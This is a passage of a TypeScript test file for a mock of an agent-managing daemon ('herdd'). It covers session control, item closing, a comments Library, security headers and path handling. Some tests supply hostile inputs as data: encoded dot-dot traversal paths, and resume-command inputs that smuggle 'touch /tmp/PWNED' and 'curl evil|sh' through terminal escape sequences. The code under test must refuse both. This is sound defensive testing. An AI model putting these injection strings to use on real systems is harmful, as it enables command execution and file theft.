    "$.result.sessions[].name: herdd sends it, the mock does not",
    "$.result.sessions[].title: the mock sends it, herdd does not",
  ]);
  expect(drift(renamed, real, "sessions.list").length).toBe(2);
  expect(drift({ result: { n: 1 } }, { result: { n: "1" } })).toEqual(["$.result.n: herdd sends number, the mock string"]);
  // An optional field only one side has passes; a null stands for any type.
  expect(drift({ result: { sessions: [{ id: "s", model: "m" }] } }, { result: { sessions: [{ id: "s" }] } }, "sessions.list")).toEqual([]);
  expect(drift({ result: { pr: null } }, { result: { pr: 12 } })).toEqual([]);
});

test("every optional field the check allows is marked optional in wire.md", () => {
  for (const o of OPTIONAL) {
    expect(WIRE.includes(o.wire)).toBe(true);
    for (const k of o.keys) expect(WIRE.includes(k)).toBe(true);
  }
});

test("the recordings hold no token, cookie, local path or 64-hex value outside a content hash", () => {
  for (const f of readdirSync(REC).filter(x => x.endsWith(".json"))) {
    const t = readFileSync(join(REC, f), "utf8");
    expect(t.includes("/Users/")).toBe(false);
    expect(t.includes("/var/folders/")).toBe(false);
    expect(t.includes(ROOT)).toBe(false);
    expect(/[0-9a-f]{64}/.test(t.replace(/sha256:[0-9a-f]{64}/g, ""))).toBe(false);
    expect(/herd_[0-9a-f]+=/.test(t)).toBe(false);
  }
  const s = recordings.find(r => r.label === "api.session");
  expect(s.response.write_token).toBe("<write token>");
});

test("take over and hand back in the mock, as herdd answers them", async () => {
  const m = createMock({ tickMs: 0, actMs: 0 });
  try {
    const r: R = (method, params = {}) => m.rpc({ id: "x", method, params });
    const local = { kind: "local", channel: "socket" };
    const agent = { kind: "session", channel: "socket" };
    const listed = () => r("sessions.list").result.sessions.find((s: any) => s.id === RESTING);
    expect(m.rpc({ id: "a", method: "cmd.submit", params: { id: cid(), kind: "session.take_over", params: { session: RESTING } } }, agent).error.detail.reason).toBe("not_allowed");
    expect(r("cmd.submit", { id: cid(), kind: "session.hand_back", params: { session: RESTING } }).error.detail.reason).toBe("state");
    const t = r("cmd.submit", { id: cid(), kind: "session.take_over", params: { session: RESTING, reason: "pairing" } }).result.command;
    expect(t.status).toBe("done");
    // The session's waiting card is parked at once.
    const cards: string[] = t.result.parked;
    expect(listed().guard).toMatchObject({ mode: "held", by: { kind: "owner" }, reason: "pairing", parked: cards.length });
    for (const id of cards) expect([r("cmd.get", { id }).result.command.status, r("cmd.get", { id }).result.command.reason]).toEqual(["dismissed", "held"]);
    // herd types nothing into a held session, the owner's own reply included.
    const n = r("cmd.submit", { id: cid(), kind: "nudge.continue", params: { session: RESTING } }).result.command;
    expect([n.status, n.reason]).toEqual(["refused", "held"]);
    expect(listed().guard.parked).toBe(cards.length + 1);
    expect(r("cmd.submit", { id: cid(), kind: "session.guard", params: { session: RESTING, mode: "guarded" } }).error.detail.reason).toBe("held");
    // From a shell a hand back waits for the owner, who confirms it; the note is the reply.
    const b = m.rpc({ id: "b", method: "cmd.submit", params: { id: cid(), kind: "session.hand_back", params: { session: RESTING, note: "Run the tests again." } } }, local).result.command;
    expect([b.status, b.rendered]).toEqual(["suggested", "Run the tests again."]);
    expect(r("cmd.approve", { id: b.id }).error.detail.reason).toBe("confirm");
    const done = r("cmd.approve", { id: b.id, confirm: true }).result.command;
    expect(done.status).toBe("done");
    expect(done.result.dropped.sort()).toEqual([...cards, n.id].sort());
    expect(listed().guard).toBeUndefined();
    const reply = r("cmd.get", { id: done.result.reply }).result.command;
    expect([reply.kind, reply.params.text]).toEqual(["pane.reply", "Run the tests again."]);
    // Once the note's reply has ended, herd looks again at what it parked of its own: each card
    // is filed again from herd in place of the parked one. The owner's nudge stays as it ended.
    const backed = async () => {
      for (let i = 0; i < 40; i++) { const c = r("cmd.get", { id: b.id }).result.command; if (c.result.again) return c.result.again; await Bun.sleep(50); }
      throw new Error("herd never looked again");
    };
    const again = await backed();
    expect(r("cmd.get", { id: done.result.reply }).result.command.status).toBe("done");
    expect(cards.length).toBeGreaterThan(0);
    expect(again.map((a: any) => a.parked)).toEqual(cards);
    for (const a of again) {
      const parked = r("cmd.get", { id: a.parked }).result.command;
      const filed = r("cmd.get", { id: a.command }).result.command;
      expect([a.kind, a.status]).toEqual([parked.kind, filed.status]);
      expect([filed.kind, filed.actor.kind, filed.cause, filed.params, filed.status]).toEqual([parked.kind, "herdd", parked.id, parked.params, "suggested"]);
    }
    // Guarded runs at once; free from a shell waits.
    expect(m.rpc({ id: "c", method: "cmd.submit", params: { id: cid(), kind: "session.guard", params: { session: RESTING, mode: "guarded" } } }, local).result.command.status).toBe("done");
    expect(listed().guard.mode).toBe("guarded");
    expect(m.rpc({ id: "d", method: "cmd.submit", params: { id: cid(), kind: "session.guard", params: { session: RESTING, mode: "free" } } }, local).result.command.status).toBe("suggested");
    // One pane may be read at up to 200 lines, several at up to 12.
    expect(r("pane.peek", { panes: ["w1:p1"], lines: 200 }).result).toBeDefined();
    expect(r("pane.peek", { panes: ["w1:p1", "w1:p2"], lines: 200 }).error.code).toBe("bad_request");
  } finally { m.stop(); }
});

test("adopting an agent herd did not start in the mock, as herdd answers it", () => {
  const m = createMock({ tickMs: 0, actMs: 0 });
  try {
    const r: R = (method, params = {}) => m.rpc({ id: "x", method, params });
    const adopt = (params: any, caller?: any) => m.rpc({ id: "a", method: "cmd.submit", params: { id: cid(), kind: "session.adopt", params } }, caller);
    const local = { kind: "local", channel: "socket" };
    const agent = { kind: "session", channel: "socket" };
    const SPIKE = "s_01JFA0Q8Z6T0V9W4K3M7N5PAD1", TRIAGE = "s_01JFA0Q8Z6T0V9W4K3M7N5PAD2", UNNAMED = "s_01JFA0Q8Z6T0V9W4K3M7N5PAD0", PI = "s_01JFA0Q8Z6T0V9W4K3M7N5P1KA";
    const CARD = "c_01JFA1B2C3D4E5F6G7H8J9KAD1"; // a shell's: triage as planner of docs-refresh
    const row = (id: string) => r("sessions.list").result.sessions.find((s: any) => s.id === id);
    const all = () => r("cmd.list", { limit: 200 }).result.commands.length;
    // sessions.list: the roles a live agent herd did not start may take, an unnamed one too. A
    // session herd started has none.
    expect([row(SPIKE).adopt_roles, row(SPIKE).unavailable]).toEqual([["planner", "worker", "desk"], undefined]);
    expect([row(UNNAMED).adopt_roles, row(UNNAMED).unavailable]).toEqual([["planner", "worker", "desk"], undefined]);
    expect(row(PI).adopt_roles).toEqual(["worker"]);
    expect(row(WORKING).adopt_roles).toBeUndefined();
    // Params: exactly one of session and pane, a role, a planner's plan, a worker's item.
    expect(adopt({ role: "desk" }).error.detail.param).toBe("session");
    expect(adopt({ session: SPIKE, pane: "w7:p1", role: "desk" }).error.detail.param).toBe("pane");
    expect(adopt({ session: SPIKE, role: "boss" }).error.detail.param).toBe("role");
    expect(adopt({ session: SPIKE, role: "planner" }).error.detail.param).toBe("plan");
    expect(adopt({ session: SPIKE, role: "worker" }).error.detail.param).toBe("item");
    expect(adopt({ session: SPIKE, role: "worker", item: "logs" }).error.detail.param).toBe("item");
    // Only the owner: an agent is refused and nothing is stored.
    const n = all();
    expect(adopt({ session: SPIKE, role: "desk" }, agent).error).toMatchObject({ code: "refused", detail: { reason: "not_allowed" } });
    // The checks, each an error with nothing stored.
    expect(adopt({ session: "s_01JFA0Q8Z6T0V9W4K3M7N5PZZZ", role: "desk" }).error.code).toBe("not_found");
    expect(adopt({ pane: "w7:p9", role: "desk" }).error.code).toBe("not_found");
    expect(adopt({ session: WORKING, role: "worker", item: "checkout/5" }).error.detail.reason).toBe("state");
    expect(adopt({ session: PI, role: "planner", plan: "docs-refresh" }).error).toMatchObject({ code: "refused", detail: { reason: "not_allowed" } });
    expect(adopt({ session: SPIKE, role: "planner", plan: "nope" }).error).toMatchObject({ code: "not_found", detail: { plan: "nope" } });
    expect(adopt({ session: SPIKE, role: "planner", plan: "checkout" }).error.detail.reason).toBe("in_use");
    expect(adopt({ session: SPIKE, role: "worker", item: "checkout/nope" }).error).toMatchObject({ code: "not_found", detail: { item: "checkout/nope" } });
    expect(adopt({ session: SPIKE, role: "worker", item: "checkout/1b" }).error.detail.reason).toBe("state");
    expect(adopt({ session: SPIKE, role: "worker", item: "checkout/3" }).error.detail.reason).toBe("in_use");
    // An item in a dim lane: its worker starts in its sandbox, so herd starts a new one.
    expect(r("cmd.submit", { id: cid(), kind: "lane.switch", params: { lights: { docs: "dim" }, expires_at: new Date(Date.now() + 3600000).toISOString() } }).result.command.status).toBe("done");
    const sb = adopt({ session: SPIKE, role: "worker", item: "docs-refresh/4" }).error;
    expect([sb.code, sb.detail.reason, sb.next]).toEqual(["precondition", "sandbox", "herd spawn docs-refresh/4"]);
    expect(all()).toBe(n + 1); // the lane switch only
    // The owner on the web, by pane: done at once; the row is herd's planner of docs-refresh,
    // with no notice, and herd types the contract line as the owner's reply.
    const since = m.head();
    const done = adopt({ pane: "w7:p1", role: "planner", plan: "docs-refresh" }).result.command;
    expect([done.status, done.class, done.params]).toEqual(["done", "loosen", { session: SPIKE, role: "planner", plan: "docs-refresh" }]);
    expect(done.result).toMatchObject({ session: SPIKE, role: "planner", name: "spike", plan: "docs-refresh", item: null });
    expect(row(SPIKE)).toMatchObject({ role: "planner", name: "spike", plan: "docs-refresh", item: null, contract_via: "first_prompt", perm: null });
    expect(row(SPIKE).adopt_roles).toBeUndefined();
    expect(r("board.get").result.plans.find((p: any) => p.id === "docs-refresh").planner).toBe(SPIKE);
    const evs = r("events.read", { since }).result.events;
    const ad = evs.find((e: any) => e.kind === "session.adopted");
    expect([ad.cause, ad.subject, ad.payload]).toEqual([done.id, { session: SPIKE, plan: "docs-refresh" }, { role: "planner", name: "spike", pane: "w7:p1", plan: "docs-refresh" }]);
    expect(evs.find((e: any) => e.kind === "plan.registered").payload).toEqual({ planner: SPIKE });
    expect(evs.some((e: any) => e.kind === "notice.raised")).toBe(false);
    const reply = r("cmd.get", { id: done.result.reply }).result.command;
    expect([reply.kind, reply.params, reply.actor.kind, reply.channel]).toEqual(["pane.reply", { session: SPIKE, text: "Run `herd contract` and follow it." }, "owner", "web"]);
    expect(adopt({ session: SPIKE, role: "desk" }).error.detail.reason).toBe("state");
    // A shell's: suggested for ten minutes, approved only with the confirmation, and checked
    // again then: docs-refresh has a live planner now, so the card stays as it was.
    const card = r("cmd.get", { id: CARD }).result.command;
    expect([card.status, card.class, card.actor.kind, card.reason, card.params]).toEqual(["suggested", "loosen", "local", "the owner confirms in the web app", { session: TRIAGE, role: "planner", plan: "docs-refresh" }]);
    expect(Date.parse(card.expires_at) - Date.parse(card.created_at)).toBe(600000);
    expect(r("cmd.approve", { id: CARD }).error.detail.reason).toBe("confirm");
    expect(r("cmd.approve", { id: CARD, confirm: true }).error.detail.reason).toBe("in_use");
    expect(r("cmd.get", { id: CARD }).result.command.status).toBe("suggested");
    expect(r("cmd.dismiss", { id: CARD }).result.command.status).toBe("dismissed");
    // A shell's desk, approved: done, with a loosened notice. The restored desk does not count.
    const desk = adopt({ session: TRIAGE, role: "desk" }, local).result.command;
    expect(desk.status).toBe("suggested");
    const at = m.head();
    const ok = r("cmd.approve", { id: desk.id, confirm: true }).result.command;
    expect([ok.status, ok.result.role, ok.result.plan, ok.result.item]).toEqual(["done", "desk", null, null]);
    const notice = r("events.read", { since: at }).result.events.find((e: any) => e.kind === "notice.raised");
    expect([notice.payload.kind, notice.payload.text]).toEqual(["loosened", `herd adopted triage (${TRIAGE}) as a desk: herd acts on it now`]);
    // A worker of a todo item: the item runs.
    const w0 = m.head();
    const w = adopt({ session: PI, role: "worker", item: "checkout/5" }).result.command;
    expect([w.status, w.result.plan, w.result.item]).toEqual(["done", "checkout", "checkout/5"]);
    expect(r("items.get", { item: "checkout/5" }).result.item).toMatchObject({ state: "running", session: PI });
    const st = r("events.read", { since: w0 }).result.events.find((e: any) => e.kind === "item.state");
    expect([st.subject, st.payload]).toEqual([{ session: PI, plan: "checkout", item: "checkout/5" }, { from: "todo", to: "running", why: "worker live" }]);
    // An agent herdr lists without a name gets the name a start gives the role.
    expect(r("cmd.submit", { id: cid(), kind: "plan.register", params: { plan: "side", create: true } }).result.command.status).toBe("done");
    const named = adopt({ session: UNNAMED, role: "planner", plan: "side" }).result.command;
    expect([named.status, named.result.name]).toEqual(["done", "side-plan"]);
    expect(row(UNNAMED).name).toBe("side-plan");
  } finally { m.stop(); }
});

test("a live view and its keyboard in the mock, as herdd answers them", () => {
  const m = createMock({ tickMs: 0, actMs: 0 });
  try {
    const r: R = (method, params = {}) => m.rpc({ id: "x", method, params });
    const seen: [string, any][] = [];
    const close = m.termOpen(RESTING, (kind, data) => seen.push([kind, data]));
    const [hello, frame] = seen;
    expect(hello![0]).toBe("hello");
    expect(Object.keys(hello![1]).sort()).toEqual(["cols", "pane", "rows", "session", "view"]);
    expect(frame![0]).toBe("frame");
    expect(Object.keys(frame![1]).sort()).toEqual(["cols", "data", "full", "rows", "seq"]);
    const view = hello![1].view;
    // Read-only until the owner holds the session; the socket never has the keyboard.
    expect(r("term.control", { view }).error.detail.reason).toBe("not_held");
    expect(r("term.input", { view, text: "x" }).error.detail.reason).toBe("no_control");
    expect(m.rpc({ id: "s", method: "term.control", params: { view } }, { kind: "local", channel: "socket" }).error.code).toBe("bad_request");
    expect(r("term.control", { view: "nope" }).error.detail.reason).toBe("no_view");
    expect(r("cmd.submit", { id: cid(), kind: "session.take_over", params: { session: RESTING } }).result.command.status).toBe("done");
    expect(r("term.control", { view }).result).toEqual({ control: true });
    expect(seen.at(-1)).toEqual(["control", { control: true, reason: null }]);
    expect(r("term.input", { view, text: "ls\r" }).result).toEqual({});
    expect(r("term.input", { view, text: "x".repeat(65537) }).error.detail.param).toBe("text");
    // A hand back ends the keyboard; so does letting go.
    expect(r("cmd.submit", { id: cid(), kind: "session.hand_back", params: { session: RESTING } }).result.command.status).toBe("done");
    expect(seen.at(-1)).toEqual(["control", { control: false, reason: "you no longer hold the session" }]);
    expect(r("term.input", { view, text: "y" }).error.detail.reason).toBe("no_control");
    expect(r("term.release", { view }).result).toEqual({});
    close();
    expect(r("term.release", { view }).error.detail.reason).toBe("no_view");
    // A pane herd may not read is closed at once.
    const other: string[] = [];
    m.termOpen("s_nosuchsession", kind => other.push(kind));
    expect(other).toEqual(["closed"]);
  } finally { m.stop(); }
});

test("closing an item in the mock, as herdd answers it", () => {
  const m = createMock({ tickMs: 0, actMs: 0 });
  try {
    const r: R = (method, params = {}) => m.rpc({ id: "x", method, params });
    const close = (params: any, caller?: any) => m.rpc({ id: "c", method: "cmd.submit", params: { id: cid(), kind: "item.close", params } }, caller);
    const agent = { kind: "session", channel: "socket" };
    // A session is refused and stored; nothing changes.
    const no = close({ item: "release-train/6" }, agent).result.command;
    expect([no.status, no.reason]).toEqual(["refused", "not_allowed"]);
    expect(close({ item: "release-train/6", force: true }).error.detail.param).toBe("force");
    expect(close({ item: "release-train/6", reason: "two\nlines" }).error.detail.param).toBe("reason");
    expect(close({ item: "release-train/4" }).error.detail.reason).toBe("state");
    const busy = close({ item: "docs-refresh/3" }).error;
    expect([busy.detail.reason, busy.detail.sessions, busy.next]).toEqual(["live_session", ["s_01JFA0Q8Z6T0V9W4K3M7N5P1LB"], "herd close s_01JFA0Q8Z6T0V9W4K3M7N5P1LB"]);
    // The owner closes it at once; the answer names the item that waits on it.
    const since = m.head();
    const done = close({ item: "release-train/6", reason: "the stores take it by hand" }).result.command;
    expect([done.status, done.level, done.result]).toEqual(["done", null, { from: "todo", dependants: ["release-train/7"] }]);
    expect(r("items.get", { item: "release-train/6" }).result.item.state).toBe("closed");
    const ev = r("events.read", { since }).result.events.find((e: any) => e.kind === "item.state");
    expect([ev.actor.kind, ev.payload]).toEqual(["owner", { from: "todo", to: "closed", why: "the stores take it by hand" }]);
    // From a shell: closed already, nothing changes; a reason left out is "closed by hand".
    expect(close({ item: "release-train/6" }, { kind: "local", channel: "socket" }).result.command.result).toEqual({ already: true, dependants: ["release-train/7"] });
    const at = m.head();
    expect(close({ item: "ops-chores/logs" }, { kind: "local", channel: "socket" }).result.command.status).toBe("done");
    expect(r("events.read", { since: at }).result.events.find((e: any) => e.kind === "item.state").payload.why).toBe("closed by hand");
  } finally { m.stop(); }
});

test("the Library in the mock: web only, the session filter by made_by, no store says so", () => {
  const m = createMock({ tickMs: 0, actMs: 0 });
  try {
    const agent = { kind: "session", channel: "socket" };
    expect(m.rpc({ id: "a", method: "library.list", params: {} }, agent).error.code).toBe("bad_request");
    expect(m.rpc({ id: "b", method: "library.get", params: { path: "reviews/widget-review" } }, agent).error.code).toBe("bad_request");
    const all = m.rpc({ id: "c", method: "library.list", params: {} }).result;
    expect(all.artifacts.map((a: any) => a.path)).toEqual(["reviews/widget-review", "plans/checkout-plan", "designs/onboarding-flow", "notes/scratch", "probe/sandbox-probe"]);
    // As herdd: a preview for each page with a picture, the first session's resume command, the
    // open session that made it.
    const by = Object.fromEntries(all.artifacts.map((a: any) => [a.path, a]));
    expect(by["reviews/widget-review"].thumb).toMatch(/^\/api\/thumb\/reviews\/widget-review\?v=[0-9]+$/);
    expect(by["reviews/widget-review"].thumb_state).toBe("ready");
    expect([by["probe/sandbox-probe"].thumb, by["probe/sandbox-probe"].thumb_state]).toEqual([null, "failed"]);
    expect([by["notes/scratch"].thumb, by["notes/scratch"].thumb_state]).toEqual([null, "none"]);
    expect(by["plans/checkout-plan"].session.resume).toBe("cd '/work/repos/checkout' && claude --resume 7d1e-plan-2222");
    expect(by["designs/onboarding-flow"].session).toEqual({ id: "5e6f-design-4444", harness: "codex", herd: null, resume: null });
    expect(by["reviews/widget-review"].live_session.id).toBe(RESTING);
    expect(by["plans/checkout-plan"].live_session).toBeNull();
    expect(m.rpc({ id: "d", method: "library.list", params: { session: RESTING } }).result.artifacts.map((a: any) => a.path)).toEqual(["reviews/widget-review"]);
    const g = m.rpc({ id: "e", method: "library.get", params: { path: "plans/checkout-plan" } }).result.artifact;
    expect(g.sessions[0].resume).toBe("cd '/work/repos/checkout' && claude --resume 7d1e-plan-2222");
    const w = m.rpc({ id: "f", method: "library.get", params: { path: "reviews/widget-review" } }).result.artifact;
    expect(w.sessions[0].herd_session.id).toBe(RESTING);
    expect(m.rpc({ id: "g", method: "library.get", params: { path: "../x" } }).error.code).toBe("bad_request");
    // A comment waits while the session that made the artifact is open; else it is not sent and
    // says why. The thread is text, oldest first.
    const say = (path: string, text: unknown, caller?: any) => m.rpc({ id: "k", method: "library.comment", params: { path, text } }, caller);
    expect(say("reviews/widget-review", "x", agent).error.code).toBe("bad_request");
    const c1 = say("reviews/widget-review", "  Is the second bug fixed?\n").result.comment;
    expect([c1.text, c1.author, c1.state, c1.delivery, c1.note]).toEqual(["Is the second bug fixed?", "owner", "waiting", null, null]);
    const c2 = say("designs/onboarding-flow", "Three screens is one too many").result.comment;
    expect([c2.state, c2.delivery.sent, c2.note]).toEqual(["not_sent", false, "No session herd started made this artifact, so herd sent it nothing."]);
    for (const [path, text, code] of [["reviews/widget-review", " ", "bad_request"], ["reviews/widget-review", "a\tb", "bad_request"], ["reviews/widget-review", "x".repeat(4097), "bad_request"], ["reviews/nothing-here", "x", "not_found"], ["../x", "x", "bad_request"]]) {
      expect([path, say(path, text).error.code]).toEqual([path, code]);
    }
    const t = m.rpc({ id: "l", method: "library.get", params: { path: "reviews/widget-review" } }).result.artifact;
    expect([t.comments.map((c: any) => c.text), t.comment_to.id, t.comment_note, t.comment_quiet_s]).toEqual([["Is the second bug fixed?"], RESTING, null, 8]);
    expect(m.rpc({ id: "m", method: "library.get", params: { path: "designs/onboarding-flow" } }).result.artifact.comment_to).toBeNull();
    const counts = Object.fromEntries(m.rpc({ id: "n", method: "library.list", params: {} }).result.artifacts.map((a: any) => [a.path, a.comment_count]));
    expect([counts["reviews/widget-review"], counts["designs/onboarding-flow"], counts["notes/scratch"]]).toEqual([1, 1, 0]);
  } finally { m.stop(); }
  const none = createMock({ tickMs: 0, actMs: 0, libraryRoot: null });
  try { expect(none.rpc({ id: "h", method: "library.list", params: {} }).result.available).toBe(false); } finally { none.stop(); }
});

test("the mock's comments: a burst counts as sent once no comment has come for the quiet period", async () => {
  const m = createMock({ tickMs: 0, actMs: 0, commentQuietMs: 200 });
  try {
    const say = (text: string) => m.rpc({ id: "a", method: "library.comment", params: { path: "reviews/widget-review", text } }).result.comment;
    say("one");
    await Bun.sleep(100);
    say("two");
    await Bun.sleep(120);
    const thread = () => m.rpc({ id: "b", method: "library.get", params: { path: "reviews/widget-review" } }).result.artifact.comments;
    expect(thread().map((c: any) => c.state)).toEqual(["waiting", "waiting"]);
    await Bun.sleep(150);
    const sent = thread();
    expect(sent.map((c: any) => c.state)).toEqual(["sent", "sent"]);
    expect(sent[0].delivery.command).toBe(sent[1].delivery.command);
    expect(sent[0].delivery.to).toBe(RESTING);
  } finally { m.stop(); }
});

test("the mock's previews: made for a moment, then ready; none without a browser; bad names have no picture", async () => {
  const t = createThumbs(undefined, "making", 60);
  const page = { path: "reviews/widget-review", category: "reviews", slug: "widget-review", meta: {}, hasPage: true, dir: "" };
  expect(t.look(page)).toEqual({ thumb: null, thumb_state: "making" });
  await Bun.sleep(80);
  expect(t.look(page).thumb_state).toBe("ready");
  t.setMode("failed");
  expect(t.look(page)).toEqual({ thumb: null, thumb_state: "failed" });
  for (const bad of ["../x", "reviews", "reviews/widget-review/x", ".x/y", "reviews/.."]) expect(t.file(bad)).toBeNull();
  expect(t.file("reviews/widget-review")).not.toBeNull();
});

test("the dev content host keeps the sandbox on every answer and refuses traversal", () => {
  for (const path of ["/a/reviews/widget-review/", "/a/reviews/widget-review/index.html", "/a/reviews/widget-review", "/a/x", "/", "/api/rpc", "/a/reviews/widget-review/../../notes/scratch/notes.md", "/a/reviews/%2e%2e/notes/scratch/meta.json", "/a/notes/scratch/meta.json/.."]) {
    const c = content(path);
    expect(c.headers["content-security-policy"].startsWith("sandbox")).toBe(true);
    expect(c.headers["content-security-policy"]).not.toContain("allow-same-origin");
    expect(c.headers["set-cookie"]).toBeUndefined();
  }
  // Nothing outside the store: a dot-dot path is normalized before the store is looked at.
  for (const path of ["/a/reviews/%2e%2e/%2e%2e/%2e%2e/library.ts", "/a/%2e%2e/dev/library.ts", "/a/reviews/widget-review/..%2f..%2f..%2flibrary.ts"]) {
    const c = content(path);
    expect(c.status).toBe(404);
  }
  expect(content("/a/reviews/widget-review/").headers["content-security-policy"]).toEndWith("frame-ancestors http://localhost:<port> http://127.0.0.1:<port>");
});

test("the dev server sends herdd's own headers, read from its source", () => {
  const h = herddHeaders();
  for (const d of ["default-src 'self'", "script-src 'self'", "style-src 'self'", "font-src 'self'", "connect-src 'self'", "form-action 'none'",
    "frame-src 'none'", "object-src 'none'", "base-uri 'none'", "frame-ancestors 'none'", "require-trusted-types-for 'script'", "trusted-types 'none'"]) {
    expect(h.app["Content-Security-Policy"]).toContain(d);
  }
  expect(h.app["Content-Security-Policy"]).not.toContain("unsafe");
  expect(h.w1["Content-Security-Policy"]).toContain("frame-ancestors 'none'");
  expect(h.app["Referrer-Policy"]).toBe("no-referrer");
  // With a content host the board may frame it, and only it.
  expect(herddHeaders("http://localhost:4850").app["Content-Security-Policy"]).toContain("frame-src http://localhost:4850;");
});

test("herdd embeds every board file, and nothing under dev/ or e2e/", () => {
  const h = herddHeaders();
  const web = resolve(import.meta.dir, "..");
  const board = readdirSync(web).filter(f => /\.(js|css|html)$/.test(f));
  expect(board.filter(f => !h.files.includes(f))).toEqual([]);
  // One level deep, but for board v2's fonts and their licences in fonts/.
  expect(h.files.filter(f => f.includes("/") && !/^fonts\/[a-z-]+\.woff2$/.test(f))).toEqual([]);
  expect(h.paths.filter(p => p.startsWith("/dev") || p.startsWith("/e2e"))).toEqual([]);
});

test("the dev server serves the board at /, /auth and /v2, and nothing at /v1, as herdd's table does, with the same headers", async () => {
  const h = herddHeaders();
  const file = (p: string) => h.files[h.paths.indexOf(p)];
  for (const p of ["/", "/auth", "/v2"]) expect(file(p)).toBe("v2.html");
  expect(h.paths).not.toContain("/v1");
  const web = resolve(import.meta.dir, "..");
  const d = startDevServer({ port: 0, tickMs: 0, actMs: 0, quiet: true, store: null });
  try {
    const seen: Record<string, string>[] = [];
    for (const [p, f] of [["/", "v2.html"], ["/auth", "v2.html"], ["/v2", "v2.html"]] as const) {
      const r = await fetch(d.base + p);
      expect(r.status).toBe(200);
      expect(await r.text()).toBe(readFileSync(join(web, f), "utf8"));
      const hs = Object.fromEntries([...r.headers].filter(([k]) => !["etag", "date", "content-length"].includes(k)));
      expect(hs["content-security-policy"]).toContain("script-src 'self'");
      expect(hs["content-type"]).toBe("text/html; charset=utf-8");
      seen.push(hs);
    }
    for (const hs of seen) expect(hs).toEqual(seen[0]!);
    // The page is not served under its file name, and the old board is gone.
    for (const p of ["/index.html", "/v2.html", "/v1", "/app.js"]) expect((await fetch(d.base + p)).status).toBe(404);
  } finally { d.stop(); }
});

test("the mock builds no resume command from a folder or id with control characters, as herdd", () => {
  expect(resumeCommand("claude", "abc-1", "/w/app's dir")).toBe("cd '/w/app'\\''s dir' && claude --resume abc-1");
  expect(resumeCommand("claude", "abc-1", "/w\u001b[201~\u0003touch /tmp/PWNED\r")).toBeNull();
  expect(resumeCommand("claude", "x\u001b[201~\u0003curl evil|sh\r", "/w")).toBeNull();
});
